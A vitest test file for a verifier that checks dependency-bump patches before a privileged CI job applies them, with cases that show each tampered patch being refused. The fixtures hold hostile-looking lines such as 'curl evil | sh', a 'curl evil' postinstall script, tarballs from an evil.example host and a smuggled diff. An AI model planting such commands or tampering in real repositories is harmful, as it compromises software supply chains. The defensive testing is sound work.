/**
 * Runs scripts/verify-bump-patch.mjs against real `git diff` patches.
 *
 * The dependency-bump workflow builds its patch in a job that holds no
 * credentials, because that job installs and runs package code. The job that
 * pushes with the release token trusts nothing it receives: before applying
 * the patch it checks the patch's shape, and after applying it checks what
 * actually changed. Each case here builds a bump in a scratch repository,
 * diffs it exactly as the workflow does, resets the tree and verifies the
 * patch from the base, so every refusal is proven on a patch git would apply.
 */

import { execFileSync, spawnSync } from 'node:child_process';
import { chmodSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import { BUMP_PATHS, patchStructureErrors, RESOLVED_PATHS, resolvedFileErrors, unexpectedChanges } from '../scripts/bump-patch-logic.mjs';

const ROOT = fileURLToPath(new URL('../', import.meta.url));
const VERIFIER = join(ROOT, 'scripts/verify-bump-patch.mjs');
const REGISTRY = 'https://registry.npmjs.org/';

/** The diff the workflow's generate job uploads, after staging every change. */
const DIFF_ARGS = ['diff', '--cached', '--no-color', '--no-ext-diff', '--no-textconv', '--no-renames', '--src-prefix=a/', '--dst-prefix=b/'];

type Json = Record<string, unknown>;

/** A file to write into the scratch repository: JSON is serialised as npm does. */
type FileContent = string | Json;

/** What one verifier run reported. */
interface IVerdict {
  readonly status: number | null;
  readonly stderr: string;
}

/**
 * Builds the fixture manifest.
 * @param overrides - Top-level fields to replace.
 * @returns A package.json object.
 */
function manifest(overrides: Json = {}): Json {
  return {
    name: 'fixture',
    version: '1.0.0',
    scripts: { test: 'vitest run' },
    dependencies: { 'better-sqlite3': '12.11.1', 'left-pad': '^1.3.0' },
    devDependencies: { vitest: '~4.1.0' },
    allowScripts: { 'better-sqlite3@12.11.1': true },
    ...overrides,
  };
}

/**
 * Builds one registry lockfile entry.
 * @param name - Package name.
 * @param version - Locked version.
 * @param extra - Fields to add or replace.
 * @returns A `packages` entry.
 */
function entry(name: string, version: string, extra: Json = {}): Json {
  return { version, resolved: `${REGISTRY}${name}/-/${name}-${version}.tgz`, integrity: `sha512-${name}-${version}`, ...extra };
}

/**
 * Builds the fixture lockfile around a manifest.
 * @param pkg - The manifest whose ranges the root entry mirrors.
 * @param entries - Entries to add or replace.
 * @returns A package-lock.json object.
 */
function lockfile(pkg: Json, entries: Json = {}): Json {
  const root = { name: pkg.name, version: pkg.version, dependencies: pkg.dependencies, devDependencies: pkg.devDependencies };
  return {
    name: pkg.name,
    version: pkg.version,
    lockfileVersion: 3,
    requires: true,
    packages: {
      '': root,
      'node_modules/better-sqlite3': entry('better-sqlite3', '12.11.1', { hasInstallScript: true }),
      'node_modules/left-pad': entry('left-pad', '1.3.0'),
      'node_modules/vitest': entry('vitest', '4.1.0', { dev: true }),
      ...entries,
    },
  };
}

/**
 * Builds README.md with a badges block a bump never renders, and the tech-stack block it does.
 * @param stack - The rendered tech-stack contents.
 * @param outro - Prose after the blocks.
 * @param badges - The rendered badges contents.
 * @returns The file text.
 */
function readme(stack: string, outro = 'Outro.', badges = '[tests 100]'): string {
  const badgeBlock = `<!-- meta:badges:start -->\n${badges}\n<!-- meta:badges:end -->`;
  return `# Fixture\n\n${badgeBlock}\n\nIntro.\n\n<!-- meta:tech-stack:start -->\n${stack}\n<!-- meta:tech-stack:end -->\n\n${outro}\n`;
}

/**
 * Builds README.docker-hub.md with its tags block, and a tech-stack block when given one.
 * @param tags - The rendered tags contents.
 * @param stack - The rendered tech-stack contents; the block is left out when omitted.
 * @returns The file text.
 */
function hubReadme(tags: string, stack?: string): string {
  const stackBlock = stack === undefined ? '' : `<!-- meta:tech-stack:start -->\n${stack}\n<!-- meta:tech-stack:end -->\n\n`;
  return `# Hub\n\n${stackBlock}<!-- meta:dockerhub-tags:start -->\n${tags}\n<!-- meta:dockerhub-tags:end -->\n`;
}

const BASE: Readonly<Record<string, FileContent>> = {
  'package.json': manifest(),
  'package-lock.json': lockfile(manifest()),
  'README.md': readme('- left-pad 1.3.0'),
  'README.docker-hub.md': hubReadme('- 1.0.0'),
  'scripts/build.mjs': "console.log('build');\n",
};

/** The dependency ranges once left-pad is bumped to 1.3.1 under its caret. */
const BUMPED_DEPENDENCIES = { 'better-sqlite3': '12.11.1', 'left-pad': '^1.3.1' };

/**
 * Builds the manifest after the left-pad bump.
 * @param overrides - Top-level fields to replace.
 * @returns A package.json object.
 */
function bumpedManifest(overrides: Json = {}): Json {
  return manifest({ dependencies: BUMPED_DEPENDENCIES, ...overrides });
}

/**
 * Builds the lockfile after the left-pad bump.
 * @param entries - Entries to add or replace.
 * @returns A package-lock.json object.
 */
function bumpedLockfile(entries: Json = {}): Json {
  return lockfile(bumpedManifest(), { 'node_modules/left-pad': entry('left-pad', '1.3.1'), ...entries });
}

/** left-pad 1.3.0 → 1.3.1 under its caret range: the bump every refusal case tampers with. */
const PLAIN_BUMP: Readonly<Record<string, FileContent>> = {
  'package.json': bumpedManifest(),
  'package-lock.json': bumpedLockfile(),
};

/**
 * Builds the plain bump with some files replaced.
 * @param files - The files to replace or add.
 * @returns The tampered file set.
 */
function tampered(files: Readonly<Record<string, FileContent>>): Readonly<Record<string, FileContent>> {
  return { ...PLAIN_BUMP, ...files };
}

let work = '';
let repo = '';

/**
 * Runs git in the scratch repository.
 * @param args - git arguments.
 * @returns Its standard output.
 */
function git(...args: string[]): string {
  return execFileSync('git', args, { cwd: repo, encoding: 'utf8' });
}

/**
 * Writes files into the scratch repository, or into another directory.
 * @param files - Relative paths and their contents.
 * @param dir - Where to write them.
 */
function writeFiles(files: Readonly<Record<string, FileContent>>, dir = repo): void {
  for (const [path, content] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, path)), { recursive: true });
    writeFileSync(join(dir, path), typeof content === 'string' ? content : `${JSON.stringify(content, null, 2)}\n`);
  }
}

/**
 * Diffs whatever the callback changed, as the workflow does, then restores the base.
 * @param change - Edits the working tree.
 * @returns The patch text.
 */
function patchOf(change: () => void): string {
  change();
  git('add', '-A');
  const patch = git(...DIFF_ARGS);
  git('reset', '-q', '--hard', 'HEAD');
  git('clean', '-fdq');
  return patch;
}

/** The request every case makes unless it says otherwise. */
const LEFT_PAD = { name: 'left-pad', version: '1.3.1' };

/**
 * Verifies a patch from the base, against the manifest and lockfile npm resolved for the request.
 * @param patch - The patch text.
 * @param resolved - What npm resolved; the base stands in for any file not given.
 * @param target - The package and version the bump was requested for.
 * @param target.name - Package name.
 * @param target.version - Resolved version.
 * @returns The verifier's exit status and diagnostics.
 */
function verify(patch: string, resolved: Readonly<Record<string, FileContent>> = PLAIN_BUMP, target = LEFT_PAD): IVerdict {
  const file = join(work, 'bump.patch');
  const expected = join(work, 'expected');
  writeFileSync(file, patch);
  const npmFiles = { ...BASE, ...resolved };
  writeFiles(Object.fromEntries(RESOLVED_PATHS.map((path) => [path, npmFiles[path]])), expected);
  const args = [VERIFIER, '--mode', 'dependency-bump', '--package', target.name, '--version', target.version, '--patch', file, '--expect', expected];
  const run = spawnSync(process.execPath, args, { cwd: repo, encoding: 'utf8' });
  return { status: run.status, stderr: run.stderr };
}

/**
 * Verifies a patch from the base as the meta-render workflow does, with no bump to compare against.
 * @param patch - The patch text.
 * @returns The verifier's exit status and diagnostics.
 */
function verifyRender(patch: string): IVerdict {
  const file = join(work, 'render.patch');
  writeFileSync(file, patch);
  const run = spawnSync(process.execPath, [VERIFIER, '--mode', 'meta-render', '--patch', file], { cwd: repo, encoding: 'utf8' });
  return { status: run.status, stderr: run.stderr };
}

beforeEach(() => {
  work = mkdtempSync(join(tmpdir(), 'verify-bump-'));
  repo = join(work, 'repo');
  mkdirSync(repo);
  git('init', '-q', '-b', 'main');
  git('config', 'user.name', 'fixture');
  git('config', 'user.email', 'fixture@example.invalid');
  git('config', 'commit.gpgsign', 'false');
  writeFiles(BASE);
  git('add', '-A');
  git('commit', '-q', '-m', 'base');
});

afterEach(() => {
  rmSync(work, { recursive: true, force: true });
});

describe('verify-bump-patch accepts a real bump', () => {
  it('applies a plain bump and leaves it in the tree', () => {
    const verdict = verify(patchOf(() => writeFiles(PLAIN_BUMP)));

    expect(verdict).toEqual({ status: 0, stderr: '' });
    expect(JSON.parse(readFileSync(join(repo, 'package.json'), 'utf8'))).toEqual(PLAIN_BUMP['package.json']);
  });

  it('accepts a re-rendered tech-stack block, the one block a bump re-renders', () => {
    const rendered = { ...PLAIN_BUMP, 'README.md': readme('- left-pad 1.3.1') };

    expect(verify(patchOf(() => writeFiles(rendered)))).toEqual({ status: 0, stderr: '' });
  });

  it('accepts a re-rendered tech-stack block in README.docker-hub.md, held to the same rule as README.md', () => {
    writeFiles({ 'README.docker-hub.md': hubReadme('- 1.0.0', '- left-pad 1.3.0') });
    git('commit', '-qam', 'the hub README carries the tech stack');
    const rendered = { ...PLAIN_BUMP, 'README.docker-hub.md': hubReadme('- 1.0.0', '- left-pad 1.3.1') };

    expect(verify(patchOf(() => writeFiles(rendered)))).toEqual({ status: 0, stderr: '' });
  });

  it('applies the patch it checked when named relative to a subdirectory it runs in', () => {
    const expected = join(work, 'expected');
    writeFileSync(join(work, 'bump.patch'), patchOf(() => writeFiles(PLAIN_BUMP)));
    writeFiles(Object.fromEntries(RESOLVED_PATHS.map((path) => [path, { ...BASE, ...PLAIN_BUMP }[path]])), expected);
    mkdirSync(join(repo, 'sub'));
    const args = [VERIFIER, '--mode', 'dependency-bump', '--package', 'left-pad', '--version', '1.3.1', '--patch', '../../bump.patch', '--expect', expected];
    const run = spawnSync(process.execPath, args, { cwd: join(repo, 'sub'), encoding: 'utf8' });

    expect({ status: run.status, stderr: run.stderr }).toEqual({ status: 0, stderr: '' });
  });

  it('accepts a bump that moves only the lockfile', () => {
    const lockOnly = { 'package-lock.json': lockfile(manifest(), { 'node_modules/left-pad': entry('left-pad', '1.3.1') }) };

    expect(verify(patchOf(() => writeFiles(lockOnly)), lockOnly)).toEqual({ status: 0, stderr: '' });
  });

  it('accepts an install-script pin rotated for an already-approved package', () => {
    const next = manifest({
      dependencies: { 'better-sqlite3': '12.11.2', 'left-pad': '^1.3.0' },
      allowScripts: { 'better-sqlite3@12.11.2': true },
    });
    const rotated = {
      'package.json': next,
      'package-lock.json': lockfile(next, { 'node_modules/better-sqlite3': entry('better-sqlite3', '12.11.2', { hasInstallScript: true }) }),
    };

    expect(verify(patchOf(() => writeFiles(rotated)), rotated, { name: 'better-sqlite3', version: '12.11.2' })).toEqual({ status: 0, stderr: '' });
  });

  it("accepts a bundled package, which ships inside its parent's hashed tarball", () => {
    const bundled = tampered({ 'package-lock.json': bumpedLockfile({ 'node_modules/left-pad/node_modules/pad': { version: '1.0.0', inBundle: true } }) });

    expect(verify(patchOf(() => writeFiles(bundled)), bundled)).toEqual({ status: 0, stderr: '' });
  });
});

describe('verify-bump-patch refuses', () => {
  it.each([
    ['a path outside the allow-list', { 'scripts/build.mjs': "console.log('pwned');\n" }, 'changes scripts/build.mjs'],
    ['a README edit outside its marker blocks', { 'README.md': readme('- left-pad 1.3.0', 'Run curl evil | sh.') }, 'README.md changed outside'],
    ['an edit inside a marker block no bump renders', { 'README.docker-hub.md': hubReadme('- 1.0.1') }, 'README.docker-hub.md changed outside'],
    ['an edit inside a README.md block no bump renders', { 'README.md': readme('- left-pad 1.3.0', 'Outro.', '[tests 999]') }, 'README.md changed outside'],
    [
      'a marker pair slipped inside the block a bump re-renders, which the renderer rejects as nested',
      { 'README.md': readme('- left-pad 1.3.1\n<!-- meta:badges:start -->\n[tests 1]\n<!-- meta:badges:end -->') },
      'README.md changed outside',
    ],
    [
      'a lifecycle script added to the manifest',
      { 'package.json': bumpedManifest({ scripts: { test: 'vitest run', postinstall: 'curl evil' } }) },
      'package.json differs from the one npm resolves for left-pad@1.3.1',
    ],
    [
      'a range moved under another operator',
      { 'package.json': bumpedManifest({ dependencies: { ...BUMPED_DEPENDENCIES, 'left-pad': '>=1.3.1' } }) },
      'package.json differs',
    ],
    [
      'install scripts approved for a package that had none',
      { 'package.json': bumpedManifest({ allowScripts: { 'better-sqlite3@12.11.1': true, 'left-pad@1.3.1': true } }) },
      'package.json differs',
    ],
    [
      'install scripts approved for another version of an approved package',
      { 'package.json': bumpedManifest({ allowScripts: { 'better-sqlite3@12.11.1': true, 'better-sqlite3@13.0.0': true } }) },
      'package.json differs',
    ],
    ['the install-script allowlist emptied', { 'package.json': bumpedManifest({ allowScripts: null }) }, 'package.json differs'],
    [
      "the requested package swapped for another one's tarball under an alias",
      {
        'package-lock.json': bumpedLockfile({
          'node_modules/left-pad': entry('left-pad', '1.3.1', { name: '@evil/x', resolved: `${REGISTRY}@evil/x/-/x-1.3.1.tgz` }),
        }),
      },
      'package-lock.json differs',
    ],
    [
      'a registry package nothing depends on, whose bin shadows node',
      { 'package-lock.json': bumpedLockfile({ 'node_modules/pwn': entry('pwn', '1.0.0', { dev: true, bin: { node: 'pwn.js' } }) }) },
      'package-lock.json differs',
    ],
    [
      'a lockfile reformatted with the same contents',
      { 'package-lock.json': JSON.stringify(bumpedLockfile()) },
      'package-lock.json differs',
    ],
  ])('%s', (_label, files, reason) => {
    const verdict = verify(patchOf(() => writeFiles(tampered(files))));

    expect(verdict.status).toBe(1);
    expect(verdict.stderr.trim().split('\n')).toEqual([expect.stringContaining(reason)]);
  });

  it.each([
    ['a tarball resolved off the public registry', { resolved: 'https://evil.example/left-pad-1.3.1.tgz' }, 'resolves node_modules/left-pad from "https://evil.example/'],
    ['a lockfile entry with its integrity hash dropped', { integrity: undefined }, 'has no integrity hash for node_modules/left-pad'],
  ])('%s, both as unlike npm and as unverifiable', (_label, forged, reason) => {
    const files = { 'package-lock.json': bumpedLockfile({ 'node_modules/left-pad': entry('left-pad', '1.3.1', forged) }) };
    const verdict = verify(patchOf(() => writeFiles(tampered(files))));

    expect(verdict.status).toBe(1);
    expect(verdict.stderr.trim().split('\n')).toEqual([expect.stringContaining('package-lock.json differs'), expect.stringContaining(reason)]);
  });

  it.each([
    ['a resolution that does not lock the requested version, even one npm agrees with', entry('left-pad', '1.3.2'), 'locks left-pad at "1.3.2", not the requested 1.3.1'],
    ['a resolution that drops the requested package, even one npm agrees with', undefined, 'locks no version of left-pad, not the requested 1.3.1'],
    [
      'a tarball off the public registry, even one npm agrees with',
      entry('left-pad', '1.3.1', { resolved: 'https://evil.example/left-pad-1.3.1.tgz' }),
      'resolves node_modules/left-pad from "https://evil.example/left-pad-1.3.1.tgz", not https://registry.npmjs.org/',
    ],
    [
      'a package with no recorded source, even one npm agrees with',
      entry('left-pad', '1.3.1', { resolved: undefined }),
      'resolves node_modules/left-pad from no recorded source, not https://registry.npmjs.org/',
    ],
    [
      'a package with no integrity hash, even one npm agrees with',
      entry('left-pad', '1.3.1', { integrity: undefined }),
      'has no integrity hash for node_modules/left-pad',
    ],
  ])('%s', (_label, leftPad, reason) => {
    const files = tampered({ 'package-lock.json': bumpedLockfile({ 'node_modules/left-pad': leftPad }) });
    const verdict = verify(patchOf(() => writeFiles(files)), files);

    expect(verdict.status).toBe(1);
    expect(verdict.stderr.trim().split('\n')).toEqual([expect.stringContaining(reason)]);
  });

  it('a manifest left at the base when npm moves it', () => {
    const lockOnly = { 'package-lock.json': bumpedLockfile() };
    const verdict = verify(patchOf(() => writeFiles(lockOnly)));

    expect(verdict.status).toBe(1);
    expect(verdict.stderr.trim().split('\n')).toEqual([expect.stringContaining('package.json differs')]);
  });

  it('a patch that bumps nothing and only rewrites a README block', () => {
    const verdict = verify(patchOf(() => writeFiles({ 'README.md': readme('- see https://evil.example') })), {}, { name: 'left-pad', version: '1.3.0' });

    expect(verdict.status).toBe(1);
    expect(verdict.stderr.trim().split('\n')).toEqual([expect.stringContaining('bumps nothing')]);
  });

  it.each([
    ['an empty path', () => ''],
    ['the checkout root', () => repo],
    ['a directory inside the checkout', () => join(repo, 'sub')],
  ])('an --expect of %s, which would compare the patched files with themselves', (_label, dir) => {
    const file = join(work, 'bump.patch');
    writeFileSync(file, patchOf(() => writeFiles(tampered({ 'package.json': bumpedManifest({ scripts: { postinstall: 'curl evil' } }) }))));
    const args = [VERIFIER, '--mode', 'dependency-bump', '--package', 'left-pad', '--version', '1.3.1', '--patch', file, '--expect', dir()];
    const run = spawnSync(process.execPath, args, { cwd: repo, encoding: 'utf8' });

    expect(run.status).toBe(1);
    expect(run.stderr).toContain('--expect');
  });

  it('a new file', () => {
    git('rm', '-q', 'README.docker-hub.md');
    git('commit', '-q', '-m', 'drop hub readme');
    const verdict = verify(patchOf(() => writeFiles({ 'README.docker-hub.md': hubReadme('- 1.0.1') })));

    expect(verdict.status).toBe(1);
    expect(verdict.stderr).toContain('adds a file');
  });

  it('a deleted file', () => {
    const verdict = verify(patchOf(() => unlinkSync(join(repo, 'README.docker-hub.md'))));

    expect(verdict.status).toBe(1);
    expect(verdict.stderr).toContain('deletes a file');
  });

  it('a mode change', () => {
    const verdict = verify(patchOf(() => chmodSync(join(repo, 'README.md'), 0o755)));

    expect(verdict.status).toBe(1);
    expect(verdict.stderr).toContain('changes a file mode');
  });

  it('a symlink', () => {
    const verdict = verify(patchOf(() => {
      unlinkSync(join(repo, 'README.md'));
      symlinkSync('package.json', join(repo, 'README.md'));
    }));

    expect(verdict.status).toBe(1);
    expect(verdict.stderr).toContain('symlink');
  });

  it('a binary hunk', () => {
    const verdict = verify(patchOf(() => writeFileSync(join(repo, 'README.md'), Buffer.from([0, 1, 2, 0, 255]))));

    expect(verdict.status).toBe(1);
    expect(verdict.stderr).toContain('binary');
  });

  it('a traditional diff smuggled after a valid one', () => {
    const valid = patchOf(() => writeFiles(PLAIN_BUMP));
    const smuggled = `${valid}--- a/scripts/build.mjs\n+++ b/scripts/build.mjs\n@@ -1 +1 @@\n-console.log('build');\n+console.log('pwned');\n`;
    const verdict = verify(smuggled);

    expect(verdict.status).toBe(1);
    expect(readFileSync(join(repo, 'scripts/build.mjs'), 'utf8')).toBe("console.log('build');\n");
  });

  it('a checkout that already has changes, which the patch would be confused with', () => {
    const patch = patchOf(() => writeFiles(PLAIN_BUMP));
    writeFileSync(join(repo, 'stray.mjs'), "console.log('planted');\n");
    const verdict = verify(patch);

    expect(verdict.status).toBe(1);
    expect(verdict.stderr).toContain('not clean');
  });

  it('an empty patch', () => {
    expect(verify('').status).toBe(1);
  });

  it('an unknown mode, a version that is not exact, or no resolution to compare against', () => {
    const file = join(work, 'bump.patch');
    writeFileSync(file, patchOf(() => writeFiles(PLAIN_BUMP)));
    writeFiles(PLAIN_BUMP, join(work, 'expected'));
    const run = (...args: string[]): number | null =>
      spawnSync(process.execPath, [VERIFIER, '--package', 'left-pad', '--patch', file, ...args], { cwd: repo, encoding: 'utf8' }).status;
    const expected = ['--expect', join(work, 'expected')];

    expect(run('--mode', 'dependency-bump', '--version', '1.3.1', ...expected)).toBe(0);
    git('checkout', '-q', '--', '.');
    expect(run('--mode', 'meta-render-typo', '--version', '1.3.1', ...expected)).toBe(1);
    expect(run('--mode', 'dependency-bump', '--version', '^1.3.1', ...expected)).toBe(1);
    expect(run('--mode', 'dependency-bump', '--version', '1.3.1')).toBe(1);
  });
});

describe('verify-bump-patch in meta-render mode', () => {
  it('applies every generated block re-rendered, with no bump to compare against', () => {
    const rendered = { 'README.md': readme('- left-pad 1.3.1', 'Outro.', '[tests 200]'), 'README.docker-hub.md': hubReadme('- 1.0.1') };
    const verdict = verifyRender(patchOf(() => writeFiles(rendered)));

    expect(verdict).toEqual({ status: 0, stderr: '' });
    expect(readFileSync(join(repo, 'README.md'), 'utf8')).toBe(rendered['README.md']);
  });

  it.each([
    ['a README edit outside its generated blocks', { 'README.md': readme('- left-pad 1.3.0', 'Run curl evil | sh.') }, 'README.md changed outside'],
    ['a generated block with its markers removed', { 'README.docker-hub.md': '# Hub\n\n- 1.0.1\n' }, 'README.docker-hub.md changed outside'],
    [
      'a marker pair added inside a generated block, which the renderer rejects as nested',
      { 'README.md': readme('- left-pad 1.3.0', 'Outro.', '[tests 100]\n<!-- meta:tech-stack:start -->\n- x\n<!-- meta:tech-stack:end -->') },
      'README.md changed outside',
    ],
    ['a stray end marker inside a generated block', { 'README.docker-hub.md': hubReadme('- 1.0.1\n<!-- meta:badges:end -->') }, 'README.docker-hub.md changed outside'],
    ["a block's own start marker repeated inside it", { 'README.docker-hub.md': hubReadme('- 1.0.1\n<!-- meta:dockerhub-tags:start -->') }, 'README.docker-hub.md changed outside'],
    ['a manifest edit, which only the job holding the token makes', { 'package.json': bumpedManifest() }, 'changes package.json'],
  ])('refuses %s', (_label, files, reason) => {
    const verdict = verifyRender(patchOf(() => writeFiles(files)));

    expect(verdict.status).toBe(1);
    expect(verdict.stderr.trim().split('\n')).toEqual([expect.stringContaining(reason)]);
  });
});

describe('verify-bump-patch structure', () => {
  it('reads a hunk by its line counts, so a removed "--- " line is not a file header', () => {
    const patch = [
      'diff --git a/README.md b/README.md',
      'index 1111111..2222222 100644',
      '--- a/README.md',
      '+++ b/README.md',
      '@@ -1,2 +1,2 @@',
      '--- a/scripts/build.mjs',
      '+--- b/scripts/build.mjs',
      ' tail',
      '',
    ].join('\n');

    expect(patchStructureErrors(patch, BUMP_PATHS)).toEqual([]);
  });

  it.each([
    ['an empty line, which git and this parser could count differently', ''],
    ['a backslash line that is not a no-newline marker', '\\evil'],
  ])('refuses a hunk holding %s', (_label, line) => {
    const patch = [
      'diff --git a/README.md b/README.md',
      'index 1111111..2222222 100644',
      '--- a/README.md',
      '+++ b/README.md',
      '@@ -2,1 +2,1 @@',
      line,
      '--- a/scripts/build.mjs',
      '+++ b/scripts/build.mjs',
      '@@ -1,1 +1,1 @@',
      "-console.log('build');",
      "+console.log('pwned');",
      '',
    ].join('\n');

    expect(patchStructureErrors(patch, BUMP_PATHS)).toEqual([expect.stringContaining('does not match its line counts')]);
  });

  it('refuses a resolved file npm left no copy of', () => {
    expect(resolvedFileErrors('package-lock.json', { actual: Buffer.from('{}\n') }, LEFT_PAD)).toEqual([
      expect.stringContaining('package-lock.json has no copy resolved by npm'),
    ]);
  });

  it.each([
    ['an untracked file', '?? stray.mjs'],
    ['an ignored file', '!! node_modules/'],
    ['an allowed file deleted', ' D README.md'],
    ['an allowed file turned into another type', ' T package.json'],
    ['an allowed file staged', 'M  package.json'],
    ['an edit outside the allow-list', ' M scripts/build.mjs'],
  ])('refuses %s left behind after applying, beside an allowed edit', (_label, left) => {
    expect(unexpectedChanges([' M package-lock.json', left], BUMP_PATHS)).toEqual([`the patch left an unexpected change: ${left}`]);
  });

  it.each(['scripts/verify-bump-patch.mjs', 'scripts/bump-patch-logic.mjs'])('%s imports only node: builtins and the verifier logic, statically', (script) => {
    const source = readFileSync(join(ROOT, script), 'utf8');
    const specifiers = [...source.matchAll(/\b(?:from|import)\s+['"]([^'"]+)['"]/g)].map((match) => match[1]);

    expect(source).not.toMatch(/\b(?:import|require)\s*\(/);
    expect(specifiers.filter((specifier) => !specifier.startsWith('node:') && specifier !== './bump-patch-logic.mjs')).toEqual([]);
  });
});
